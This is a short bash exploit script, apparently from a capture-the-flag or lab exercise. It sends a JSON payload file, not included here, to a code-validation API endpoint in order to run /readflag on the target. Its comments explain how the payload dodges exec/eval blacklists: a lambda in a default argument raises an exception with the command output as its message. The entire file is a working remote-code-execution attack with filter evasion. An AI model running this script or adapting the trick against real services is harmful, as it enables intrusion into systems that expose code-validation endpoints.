#!/usr/bin/env bash
# Route A1b: default-argument trick with no exec()/eval anywhere.
# The default value is a pure expression: a lambda that raises with the
# /readflag stdout as the message. Use when exec is blacklisted or filtered.
# Usage: ./run_exfil_a1b.sh [BASE_URL]
set -u
BASE="${1:-http://127.0.0.1:17860}"
DIR="$(cd "$(dirname "$0")" && pwd)"
curl -sS -i -X POST -H 'Content-Type: application/json' \
  --data-binary @"$DIR/exfil_a1b_validate_noexec.json" "$BASE/api/v1/validate/code"
